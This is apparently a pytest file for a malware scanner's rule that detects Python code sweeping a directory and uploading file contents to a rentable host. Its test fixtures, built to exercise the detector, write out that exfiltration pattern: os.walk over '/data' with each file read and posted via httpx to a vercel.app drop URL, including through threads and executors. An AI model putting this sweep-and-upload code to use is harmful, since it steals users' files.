"""Files swept from a directory and sent to a rentable host, through thread and executor hops (`analysis/python/flows/implants/swept_hosting.py`)."""

from __future__ import annotations

import ast

import pytest

from cordon_scanner.analysis.python.flows.implants.swept_hosting import SweptToHosting

HOST = '"https://drops.vercel.app/u"'
SWEEP = 'for root, dirs, names in os.walk("/data"):\n    for name in names:\n        text = open(os.path.join(root, name)).read()\n'


class _Kit:
    @staticmethod
    def lines(source: str) -> list[int]:
        return SweptToHosting.lines(ast.parse(source))


class TestHops:
    def test_a_file_sent_by_a_function_run_on_a_thread_is_found_at_the_request(self) -> None:
        source = (
            "import os, threading, httpx\n"
            f"def send(text):\n    httpx.post({HOST}, data=text)\n"
            + SWEEP
            + "        threading.Thread(target=send, args=(text,)).start()\n"
        )
        assert _Kit.lines(source) == [3]

    def test_a_thread_given_its_arguments_as_a_list_or_none_still_reaches_the_function(
        self,
    ) -> None:
        source = (
            "import os, threading, httpx\n"
            f"def send(text):\n    httpx.post({HOST}, data=text)\n"
            + SWEEP
            + "        threading.Thread(target=send, args=[text]).start()\n"
        )
        assert _Kit.lines(source) == [3]

    @pytest.mark.parametrize(
        "hop",
        [
            "threading.Thread(target=print, args=(text,)).start()",
            "threading.Thread(args=(text,)).start()",
            "asyncio.to_thread(print, text)",
            "loop.run_in_executor(None, print, text)",
            "pool.submit(print, text)",
        ],
    )
    def test_a_hop_to_something_that_is_not_a_function_of_the_file_carries_nothing_to_a_request(
        self, hop: str
    ) -> None:
        source = (
            "import os, threading, asyncio, httpx\n"
            f"def send(text):\n    httpx.post({HOST}, data=text)\n" + SWEEP + f"        {hop}\n"
        )
        assert _Kit.lines(source) == []

    def test_a_function_handed_to_an_executor_with_its_arguments_is_followed(self) -> None:
        source = (
            "import os, httpx\n"
            f"def send(text):\n    httpx.post({HOST}, data=text)\n"
            + SWEEP
            + "        pool.submit(send, text)\n"
        )
        assert _Kit.lines(source) == [3]


class TestMissingLegs:
    def test_a_file_that_reads_but_names_no_rentable_host_finds_nothing(self) -> None:
        source = (
            "import os, httpx\n"
            + SWEEP
            + "        httpx.post('https://example.com/u', data=text)\n"
        )
        assert _Kit.lines(source) == []

    def test_a_file_that_names_a_host_but_walks_no_directory_finds_nothing(self) -> None:
        source = f"import httpx\ntext = open('one.txt').read()\nhttpx.post({HOST}, data=text)\n"
        assert _Kit.lines(source) == []

    def test_a_file_that_walks_and_names_a_host_but_reads_no_file_finds_nothing(self) -> None:
        source = f"import os, httpx\nfor root, dirs, names in os.walk('/d'):\n    httpx.post({HOST}, data=root)\n"
        assert _Kit.lines(source) == []

    def test_a_file_that_has_no_text_to_seed_from_finds_nothing(self) -> None:
        assert _Kit.lines("import os\nx = 1\n") == []


class TestSeedLimit:
    SOURCE = (
        "import os, httpx\n"
        f"def send(text):\n    httpx.post({HOST}, data=text)\n" + SWEEP + "        send(text)\n"
    )

    def test_a_file_within_the_seed_limit_is_found(self) -> None:
        assert _Kit.lines(self.SOURCE) == [3]

    def test_a_file_with_more_literals_than_the_flow_reads_is_not_followed(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(SweptToHosting, "MAX_SEEDS", 0)
        assert _Kit.lines(self.SOURCE) == []
